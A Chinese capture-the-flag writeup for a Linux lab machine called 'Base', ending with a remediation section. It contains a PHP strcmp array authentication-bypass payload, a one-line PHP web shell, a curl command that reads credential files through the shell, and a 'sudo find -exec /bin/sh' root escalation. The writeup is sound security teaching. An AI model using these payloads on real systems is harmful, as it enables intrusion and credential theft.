# Base — Writeup

## 目标与范围

本题是完整的 Linux 主机攻击链，独立从靶机初始状态开始。不要假设已经完成 Base Web，也不要依赖另一道 Challenge 创建的 Session、上传文件、Shell 或其他运行时状态。

攻击路径：

1. 侦察 HTTP 与 SSH 服务；
2. 发现公开登录目录和 Vim 交换文件；
3. 利用 PHP 7.2 的 `strcmp()` 数组参数行为绕过认证；
4. 上传 PHP 文件并取得 `www-data` 执行上下文；
5. 从应用配置中发现凭据复用；
6. 通过 SSH 登录本地用户 john，读取 User Flag；
7. 利用 sudo 授权的 GNU `find` 提升至 root，读取 Root Flag。

本题与 Base Web 复用同一个 User Flag，但有独立的 Root Flag。

## 1. 侦察目标服务

枚举目标 TCP 服务：

```bash
$ nmap -sC -sV -p- <TARGET>
```

确认 HTTP 与 SSH 服务后，先检查 Web 站点：

```bash
$ curl -i http://<TARGET>/
$ curl -i http://<TARGET>/login/
```

登录目录的 Apache 列表暴露了 `login.php`、`config.php` 和 `login.php.swp`。下载 Vim 交换文件并恢复其中的登录逻辑：

```bash
$ curl -fsS -o login.php.swp http://<TARGET>/login/login.php.swp
$ strings login.php.swp
```

## 2. PHP 7.2 认证绕过

恢复的登录代码使用 `strcmp()` 比较用户名和密码，并通过宽松比较 `== 0` 判断结果。

```php
if (strcmp($username, $_POST['username']) == 0) {
    if (strcmp($password, $_POST['password']) == 0) {
        $_SESSION['user_id'] = 1;
        header("Location: /upload.php");
        exit;
    }
}
```

PHP 7.2 中，`strcmp()` 收到数组参数时会产生警告并返回 `NULL`。由于代码使用宽松比较，`NULL == 0` 为真。应用又没有验证参数必须为字符串，因此可以用数组参数绕过认证。

在 Burp Repeater 中提交：

```http
username[]=admin&password[]=anything
```

登录成功后，应用创建 Session 并重定向到 `/upload.php`。

## 3. 上传 PHP 文件并取得 Web 执行上下文

文件上传处理程序没有验证扩展名、MIME 类型或文件内容，上传文件被保存到 Web 根目录下的 `/_uploaded/`，并由 Apache 解释执行。

创建实验用 PHP 命令执行文件：

```php
<?php
echo system($_REQUEST['cmd']);
?>
```

通过上传表单上传后，验证命令执行身份：

```bash
$ curl -i 'http://<TARGET>/_uploaded/shell.php?cmd=id'
```

结果显示执行身份为 `www-data`。

## 4. 从 Web 配置发现凭据

使用上传文件读取应用登录配置：

```bash
$ curl -fsS 'http://<TARGET>/_uploaded/shell.php?cmd=cat%20/var/www/html/login/config.php'
```

配置文件中保存了应用用户名和密码。继续枚举本地用户与服务，发现本地账户 john 复用了该密码。

这一步体现了凭据复用风险：Web 应用凭据并不应该与操作系统账户共享。即使应用认证绕过只取得 Web 服务权限，配置文件中的口令仍可能成为跨越到 SSH 用户边界的入口。

## 5. SSH 登录并读取 User Flag

使用发现的密码通过 SSH 登录 john：

```bash
$ ssh john@<TARGET>
```

确认当前身份并读取 User Flag：

```bash
john@base:~$ id
john@base:~$ cat /home/john/user.txt
```

提交 User Flag。它与 Base Web Challenge 的 Flag 相同；但本题是从初始状态独立完成 Web 阶段后，通过 SSH 到达 john，而不是复用另一道 Challenge 的状态。

## 6. 检查 sudo 权限

检查 john 被允许执行的命令：

```bash
john@base:~$ sudo -l
```

输出显示 john 可以通过 sudo 以 root 身份运行：

```text
(root) /usr/bin/find
```

GNU `find` 的 `-exec` 选项可以执行外部命令。如果允许用户以 root 身份运行 find，就可能利用它执行具有 root 权限的 Shell。

## 7. 利用 sudo find 获取 Root Flag

使用 find 的 `-exec` 执行 Shell：

```bash
john@base:~$ sudo /usr/bin/find . -exec /bin/sh -p \\; -quit
```

验证权限并读取 Root Flag：

```bash
root# id
root# cat /root/root.txt
```

确认有效 UID 为 0 后，提交完整 Root Flag。

## 漏洞根因与修复

- **信息暴露**：关闭不必要的 Apache 目录列表，并从 Web 根目录移除 Vim Swap、备份文件和源码副本。
- **认证绕过**：对输入执行严格类型验证，避免将数组传给字符串比较函数；使用严格比较，不依赖 PHP 旧版本的错误类型转换行为。
- **不安全文件上传**：对上传内容实施允许列表验证，将文件存储在 Web 根目录之外，并禁止上传目录执行 PHP。
- **凭据复用**：Web 应用账户与操作系统账户使用独立的高熵凭据；配置文件权限应限制为应用所需的最小范围。
- **sudo 授权过宽**：不要向普通用户授予可通过 `-exec` 执行任意命令的 GNU find sudo 权限。应移除该授权，改用功能受限的专用管理程序。

## 与 Base Web 的关系

Base Web 只考察从初始状态到 `www-data` 并读取 User Flag 的 Web 路径。当前综合 Base 从初始状态重新执行完整 Web 链，继续通过凭据复用取得 SSH 用户 john，再利用 sudo find 取得 Root Flag。两道 Challenge 共用同一个 Lab 镜像和 User Flag，但没有运行时依赖。
